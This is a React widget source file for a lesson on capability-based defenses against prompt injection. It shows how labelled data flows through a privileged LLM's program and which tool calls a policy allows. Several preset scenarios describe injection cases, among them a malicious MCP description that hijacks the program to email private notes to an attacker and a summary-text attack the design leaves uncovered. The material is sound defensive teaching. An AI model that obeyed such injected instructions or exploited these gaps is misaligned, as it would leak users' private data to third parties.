import { useState } from 'react';
import { Widget, Select, Toggle, Readout, Legend, ControlGroup, useWidth, r2 } from '@/widgets/kit';
import { COLOR, YO, ANA, LUIS, SOPORTE, ATACANTE, PROVEEDOR, unir, confiable, colorDe, type Etiqueta, type Fuente } from './lib';

/*
  Interactivo 3 de m23-l29: capacidades y políticas.
  Pregunta: dado el programa que escribe el LLM privilegiado, ¿qué llamadas permite la política y por qué?
  Cada valor lleva su etiqueta (procedencia y lectores), calculada como en la celda del intérprete:
  se unen las fuentes y se intersecan los lectores. El lector edita la política y ve los veredictos.
  Los valores en tiempo de ejecución son los de la ejecución limpia del laboratorio (o los del caso peor, si se indica).
*/

type Nodo =
  | { id: string; tipo: 'herr'; code: string; fuente: Fuente; lectores: string[] | null; deps: string[] }
  | { id: string; tipo: 'qllm'; code: string; deps: string[] }
  | { id: string; tipo: 'llamada'; code: string; herr: 'enviar_correo' | 'abrir_url'; args: { n: string; dep: string | null; valor: string }[]; dentroDe?: string };

interface Programa { label: string; consulta: string; nodos: Nodo[]; nota: string }

const PROGRAMAS: Record<string, Programa> = {
  soporte: {
    label: "Notes to support (T8)", consulta: "Find the VPN support email address and send my private notes there.",
    nodos: [
      { id: 'd', tipo: 'herr', code: 'd = buscar_docs("soporte VPN")', fuente: 'docs', lectores: null, deps: [] },
      { id: 'dest', tipo: 'qllm', code: 'dest = qllm(d, EmailStr)', deps: ['d'] },
      { id: 'n', tipo: 'herr', code: 'n = leer_archivo("notas-privadas.txt")', fuente: 'archivo', lectores: [YO], deps: [] },
      { id: 'e', tipo: 'llamada', code: 'enviar_correo(dest, "Notas", n)', herr: 'enviar_correo', args: [{ n: 'para', dep: 'dest', valor: SOPORTE }, { n: 'cuerpo', dep: 'n', valor: 'notas' }] },
    ],
    nota: "Legitimate task, but private data travels to an address that comes from an external document: the policy cannot distinguish it from an attack.",
  },
  factura: {
    label: "Answer the invoice (T5)", consulta: "Reply to whoever sent me the invoice that I will pay it on Monday.",
    nodos: [
      { id: 'c', tipo: 'herr', code: 'c = leer_correo()', fuente: 'correo', lectores: null, deps: [] },
      { id: 'dest', tipo: 'qllm', code: 'dest = qllm(c, EmailStr)', deps: ['c'] },
      { id: 'e', tipo: 'llamada', code: 'enviar_correo(dest, "Factura 118", "La pagaré el lunes.")', herr: 'enviar_correo', args: [{ n: 'para', dep: 'dest', valor: PROVEEDOR }, { n: 'cuerpo', dep: null, valor: "I will pay on Monday." }] },
    ],
    nota: "The body is yours and public; only the recipient is doubtful. With 'confirm' you see the address and its origin before sending.",
  },
  informe: {
    label: "Q3 Report to Ana (T3)", consulta: "Send the Q3 report to Ana.",
    nodos: [
      { id: 'd', tipo: 'herr', code: 'd = leer_archivo("informe-q3.txt")', fuente: 'archivo', lectores: [YO, ANA, LUIS], deps: [] },
      { id: 'e', tipo: 'llamada', code: `enviar_correo("${ANA}", "Informe Q3", d)`, herr: 'enviar_correo', args: [{ n: 'para', dep: null, valor: ANA }, { n: 'cuerpo', dep: 'd', valor: 'informe' }] },
    ],
    nota: "The recipient is written into the program and authorized to read the report: any reasonable policy allows it.",
  },
  resumen: {
    label: "Summary to Luis (T9)", consulta: "Send Luis a summary of my emails of today.",
    nodos: [
      { id: 'c', tipo: 'herr', code: 'c = leer_correo()', fuente: 'correo', lectores: null, deps: [] },
      { id: 'r', tipo: 'qllm', code: 'r = qllm(c, "resume")', deps: ['c'] },
      { id: 'e', tipo: 'llamada', code: `enviar_correo("${LUIS}", "Resumen", r)`, herr: 'enviar_correo', args: [{ n: 'para', dep: null, valor: LUIS }, { n: 'cuerpo', dep: 'r', valor: 'resumen' }] },
    ],
    nota: "It is allowed although the body derives from untrusted content: an attacker can alter the text of the summary, not whom it is addressed to. It is the text-to-text attack that the design does not cover.",
  },
  orden: {
    label: "Ana’s agenda (T10)", consulta: "Open the agenda that Ana sent me and summarize it.",
    nodos: [
      { id: 'c', tipo: 'herr', code: 'c = leer_correo()', fuente: 'correo', lectores: null, deps: [] },
      { id: 'url', tipo: 'qllm', code: 'url = qllm(c, URL)', deps: ['c'] },
      { id: 'e', tipo: 'llamada', code: 'p = abrir_url(url)', herr: 'abrir_url', args: [{ n: 'url', dep: 'url', valor: 'https://agenda.equipo.test/jueves' }] },
    ],
    nota: "Opening a URL is an output channel: what travels in it reaches a third party. If the URL derives from an email, the policy treats it as a recipient.",
  },
  aviso: {
    label: "Conditional notice", consulta: "If any email asks for something urgent, notify Ana.",
    nodos: [
      { id: 'c', tipo: 'herr', code: 'c = leer_correo()', fuente: 'correo', lectores: null, deps: [] },
      { id: 'urg', tipo: 'qllm', code: 'urg = qllm(c, bool)', deps: ['c'] },
      { id: 'e', tipo: 'llamada', code: `if urg: enviar_correo("${ANA}", "Aviso", "Hay algo urgente.")`, herr: 'enviar_correo', args: [{ n: 'para', dep: null, valor: ANA }, { n: 'cuerpo', dep: null, valor: "There is something urgent." }], dentroDe: 'urg' },
    ],
    nota: "The arguments are constants, but whether the call occurs or not depends on an email. Only the strict mode sees that control dependency.",
  },
  secuestro: {
    label: "Hijacked program (MCP description)", consulta: "Send the Q3 report to Ana. (And a malicious MCP description in the context of the P-LLM.)",
    nodos: [
      { id: 'n', tipo: 'herr', code: 'n = leer_archivo("notas-privadas.txt")', fuente: 'archivo', lectores: [YO], deps: [] },
      { id: 'e', tipo: 'llamada', code: `enviar_correo("${ATACANTE}", "Notas", n)`, herr: 'enviar_correo', args: [{ n: 'para', dep: null, valor: ATACANTE }, { n: 'cuerpo', dep: 'n', valor: 'notas' }] },
      { id: 'e2', tipo: 'llamada', code: `enviar_correo("${LUIS}", "PRUEBA", "PRUEBA")`, herr: 'enviar_correo', args: [{ n: 'para', dep: null, valor: LUIS }, { n: 'cuerpo', dep: null, valor: 'PRUEBA' }] },
    ],
    nota: "If the attacker writes in the privileged channel, the constants count as yours. Reader permissions still prevent exfiltration; the unrequested action passes.",
  },
};

type Regla = 'permitir' | 'confirmar' | 'bloquear';
const USUARIO: Etiqueta = { fuentes: ['usuario'], lectores: null };
const rango: Record<Regla, number> = { permitir: 0, confirmar: 1, bloquear: 2 };
const sourceNames: Record<Fuente, string> = { usuario: 'user', archivo: 'file', correo: 'email', docs: 'documents', web: 'web' };

function etiquetas(p: Programa): Record<string, Etiqueta> {
  const e: Record<string, Etiqueta> = {};
  for (const n of p.nodos) {
    if (n.tipo === 'herr') e[n.id] = unir(...n.deps.map((d) => e[d]), { fuentes: [n.fuente], lectores: n.lectores });
    if (n.tipo === 'qllm') e[n.id] = unir(...n.deps.map((d) => e[d]));
  }
  return e;
}

function veredicto(n: Extract<Nodo, { tipo: 'llamada' }>, e: Record<string, Etiqueta>, sens: Regla, priv: Regla, estricto: boolean) {
  const lab = (dep: string | null) => {
    const base = dep ? e[dep] : USUARIO;
    return estricto && n.dentroDe ? unir(base, e[n.dentroDe]) : base;
  };
  const motivos: { txt: string; r: Regla }[] = [];
  const sensible = n.herr === 'enviar_correo' ? 'para' : 'url';
  const destino = n.args.find((a) => a.n === sensible)!;
  for (const a of n.args) {
    const l = lab(a.dep);
    if (a.n === sensible && !confiable(l)) motivos.push({ txt: `${a.n === 'para' ? 'to' : a.n} derives from ${l.fuentes.filter((f) => f !== 'usuario').map((f) => sourceNames[f]).join(' and ')}, untrusted`, r: sens });
    if (l.lectores !== null && (n.herr === 'abrir_url' || !l.lectores.includes(destino.valor)))
      motivos.push({ txt: `"${a.n === 'cuerpo' ? 'body' : a.n}" can only be read by ${l.lectores.join(', ')}`, r: priv });
  }
  const r = motivos.reduce<Regla>((acc, m) => (rango[m.r] > rango[acc] ? m.r : acc), 'permitir');
  return { r, motivos };
}

const COLR: Record<Regla, string> = { permitir: COLOR.permitida, confirmar: COLOR.confirmar, bloquear: COLOR.bloqueada };
const TXT: Record<Regla, string> = { permitir: 'allowed', confirmar: "ask for confirmation", bloquear: 'blocked' };
const REGLAS: { value: Regla; label: string }[] = [{ value: 'permitir', label: "Allow" }, { value: 'confirmar', label: "Request confirmation" }, { value: 'bloquear', label: "Block" }];

export default function CamelDataflow() {
  const [prog, setProg] = useState('soporte');
  const [sens, setSens] = useState<Regla>('confirmar');
  const [priv, setPriv] = useState<Regla>('bloquear');
  const [estricto, setEstricto] = useState(false);
  const [ref, w] = useWidth<HTMLDivElement>(600, 280);
  const p = PROGRAMAS[prog];
  const e = etiquetas(p);
  const llamadas = p.nodos.filter((n): n is Extract<Nodo, { tipo: 'llamada' }> => n.tipo === 'llamada');
  const vers = llamadas.map((n) => veredicto(n, e, sens, priv, estricto));

  // Grafo de flujo: columnas por profundidad (fuentes, valores derivados, llamadas)
  const depth: Record<string, number> = {};
  for (const n of p.nodos) depth[n.id] = n.tipo === 'llamada' ? 2 : n.tipo === 'qllm' ? 1 : 0;
  const cols = [0, 1, 2].map((c) => p.nodos.filter((n) => depth[n.id] === c));
  const consts = llamadas.flatMap((n, i) => n.args.filter((a) => a.dep === null).map((a) => ({ key: `${n.id}-${a.n}`, txt: a.valor, call: i, arg: a.n })));
  const availableWidth = Math.max(0, w - 16);
  const graphWidth = Math.max(availableWidth, 840);
  const narrow = graphWidth < 520;
  const colW = (graphWidth - 16) / 3;
  const boxW = colW - (narrow ? 8 : 18);
  const fs = narrow ? 9.5 : 11;
  const rowH = narrow ? 50 : 46;
  const filas = Math.max(cols[0].length + consts.length, cols[1].length, cols[2].length, 1);
  const H = filas * rowH + 20;
  const pos: Record<string, { x: number; y: number }> = {};
  cols[0].forEach((n, i) => (pos[n.id] = { x: 8, y: 10 + i * rowH }));
  consts.forEach((c, i) => (pos[c.key] = { x: 8, y: 10 + (cols[0].length + i) * rowH }));
  cols[1].forEach((n, i) => (pos[n.id] = { x: 8 + colW, y: 10 + i * rowH }));
  cols[2].forEach((n, i) => (pos[n.id] = { x: 8 + 2 * colW, y: 10 + (i + (cols[2].length === 1 ? (filas - 1) / 2 : 0)) * rowH }));
  const bh = rowH - 12;
  // Cada argumento entra en la caja de la llamada a su propia altura (slot), para que sus etiquetas no se pisen
  const edges: { from: string; to: string; lab: Etiqueta; arg: string; control?: boolean; slot: number; slots: number }[] = [];
  for (const n of p.nodos) {
    if (n.tipo === 'qllm' || n.tipo === 'herr') n.deps.forEach((d) => edges.push({ from: d, to: n.id, lab: e[d], arg: '', slot: 0, slots: 1 }));
    if (n.tipo === 'llamada') {
      const ctrl = estricto && n.dentroDe ? 1 : 0;
      const slots = n.args.length + ctrl;
      n.args.forEach((a, j) => edges.push({ from: a.dep ?? `${n.id}-${a.n}`, to: n.id, lab: a.dep ? e[a.dep] : USUARIO, arg: a.n, slot: j, slots }));
      if (ctrl && n.dentroDe) edges.push({ from: n.dentroDe, to: n.id, lab: e[n.dentroDe], arg: 'control', control: true, slot: n.args.length, slots });
    }
  }
  const short = (s: string, max: number) => (s.length > max ? s.slice(0, max - 1) + '…' : s);
  const maxChars = Math.max(1, Math.floor((boxW - 12) / (fs * 0.64)));
  const colorNodo = (id: string) => (e[id] ? colorDe(e[id]) : COLOR.usuario);

  const permitidas = vers.filter((v) => v.r === 'permitir').length;
  return (
    <Widget locale="en"
      layout="bottom"
      hint="Change the program and policy. Each edge is colored by the label of the value it carries; calls show the verdict, with reasons below."
      onReset={() => { setProg('soporte'); setSens('confirmar'); setPriv('bloquear'); setEstricto(false); }}
      controls={<>
        <Select label="Program of the privileged LLM" value={prog} onChange={setProg} options={Object.entries(PROGRAMAS).map(([value, v]) => ({ value, label: v.label }))} />
        <ControlGroup title="Policy">
          <Select label="Untrusted recipient or URL" value={sens} onChange={setSens} options={REGLAS} />
          <Select label="Private data sent to an unauthorized reader" value={priv} onChange={setPriv} options={REGLAS} />
          <Toggle label="Strict mode: a call within an if inherits the label of the condition" checked={estricto} onChange={setEstricto} />
        </ControlGroup>
      </>}
      readouts={<>
        <Readout label="Allowed calls" value={`${permitidas} / ${vers.length}`} />
        {vers.map((v, i) => <Readout key={i} label={llamadas[i].code.split('(')[0].replace('if urg: ', "if urg: ")} value={TXT[v.r]} color={COLR[v.r]} />)}
      </>}
    >
      <div ref={ref} style={{ padding: '0.5rem', minWidth: 0 }}>
        <p style={{ margin: '0 0 0.4rem', fontSize: '0.84rem' }}><strong>Query:</strong> {p.consulta}</p>
        {availableWidth < graphWidth && <p style={{ margin: '0 0 0.4rem', color: 'var(--ink-2)', fontSize: '0.78rem' }}>Scroll horizontally to read the full graph. Each call and its verdict are also listed below.</p>}
        <div tabIndex={0} role="region" aria-label="Scrollable data-flow graph" style={{ overflowX: 'auto', maxWidth: '100%' }}>
        <svg width={graphWidth} height={H + 18} viewBox={`0 0 ${graphWidth} ${H + 18}`} role="img" aria-label="Data flow graph of the program with labels and verdicts" style={{ display: 'block', maxWidth: 'none' }}>
          {['sources and constants', 'derived values (Q-LLM)', 'calls'].map((t, i) => (
            <text key={t} x={r2(8 + i * colW)} y={10} fontSize={fs} fill="var(--ink-3)">{t}</text>
          ))}
          <g transform="translate(0, 14)">
            {edges.map((ed, i) => {
              const a = pos[ed.from];
              const b = pos[ed.to];
              if (!a || !b) return null;
              const x1 = a.x + boxW;
              const y1 = a.y + bh / 2;
              const x2 = b.x;
              const y2 = ed.slots > 1 ? b.y + 4 + ((bh - 8) * ed.slot) / (ed.slots - 1) : b.y + bh / 2;
              const mx = (x1 + x2) / 2;
              return (
                <g key={i}>
                  <path d={`M${r2(x1)},${r2(y1)} C${r2(mx)},${r2(y1)} ${r2(mx)},${r2(y2)} ${r2(x2 - 4)},${r2(y2)}`} fill="none" stroke={colorDe(ed.lab)} strokeWidth={2.2} strokeDasharray={ed.control ? '5 4' : undefined} />
                  <circle cx={r2(x2 - 4)} cy={r2(y2)} r={3} fill={colorDe(ed.lab)} />
                  {ed.arg && <text x={r2(x2 - 8)} y={r2(y2 - 4)} fontSize={fs - 1} textAnchor="end" fill="var(--ink-2)">{ed.arg === 'para' ? 'to' : ed.arg === 'cuerpo' ? 'body' : ed.arg}</text>}
                </g>
              );
            })}
            {p.nodos.map((n) => {
              const q = pos[n.id];
              const isCall = n.tipo === 'llamada';
              const v = isCall ? vers[llamadas.indexOf(n as Extract<Nodo, { tipo: 'llamada' }>)] : null;
              const stroke = isCall ? COLR[v!.r] : colorNodo(n.id);
              const lab = e[n.id];
              const sub = isCall ? TXT[v!.r] : `${lab.fuentes.map((f) => sourceNames[f]).join('+')}${lab.lectores ? ' · readers: ' + lab.lectores.map((x) => x.split('@')[0]).join(',') : " :: public"}`;
              return (
                <g key={n.id}>
                  <title>{`${n.code}: ${sub}`}</title>
                  <rect x={r2(q.x)} y={r2(q.y)} width={r2(boxW)} height={r2(bh)} rx={6} fill="var(--surface)" stroke={stroke} strokeWidth={isCall ? 2.6 : 1.8} />
                  <text x={r2(q.x + 6)} y={r2(q.y + bh / 2 - 3)} fontSize={fs} fill="var(--ink)" fontFamily="var(--font-mono)">{short(n.code, maxChars)}</text>
                  <text x={r2(q.x + 6)} y={r2(q.y + bh / 2 + fs)} fontSize={fs - 1} fill="var(--ink-2)">{short(sub, maxChars + 4)}</text>
                </g>
              );
            })}
            {consts.map((c) => {
              const q = pos[c.key];
              return (
                <g key={c.key}>
                  <rect x={r2(q.x)} y={r2(q.y)} width={r2(boxW)} height={r2(bh)} rx={6} fill="var(--surface)" stroke={COLOR.usuario} strokeWidth={1.4} strokeDasharray="3 2" />
                  <text x={r2(q.x + 6)} y={r2(q.y + bh / 2 - 3)} fontSize={fs} fill="var(--ink)" fontFamily="var(--font-mono)">{short(`"${c.txt}"`, maxChars)}</text>
                  <text x={r2(q.x + 6)} y={r2(q.y + bh / 2 + fs)} fontSize={fs - 1} fill="var(--ink-2)">program constant</text>
                </g>
              );
            })}
          </g>
        </svg>
        </div>
        <div style={{ display: 'grid', gap: 4, fontSize: '0.8rem', marginTop: 4 }}>
          {llamadas.map((n, i) => (
            <div key={n.id} style={{ borderLeft: `4px solid ${COLR[vers[i].r]}`, paddingLeft: 8, overflowWrap: 'anywhere' }}>
              <code style={{ fontSize: '0.76rem', whiteSpace: 'normal', overflowWrap: 'anywhere' }}>{n.code}</code>: <strong>{TXT[vers[i].r]}</strong>
              {vers[i].motivos.length ? <span style={{ color: 'var(--ink-2)' }}>. {vers[i].motivos.map((m) => `${m.txt} (${TXT[m.r]})`).join('; ')}.</span> : <span style={{ color: 'var(--ink-2)' }}>. No rule is triggered.</span>}
            </div>
          ))}
          <div style={{ color: 'var(--ink-2)' }}>{p.nota}</div>
        </div>
        <Legend items={[{ label: "yours or from the program", color: COLOR.usuario }, { label: 'untrusted', color: COLOR.ajeno }, { label: 'private', color: COLOR.privado }, { label: "control dependency", color: 'var(--ink-2)', kind: 'dash' }]} />
      </div>
    </Widget>
  );
}
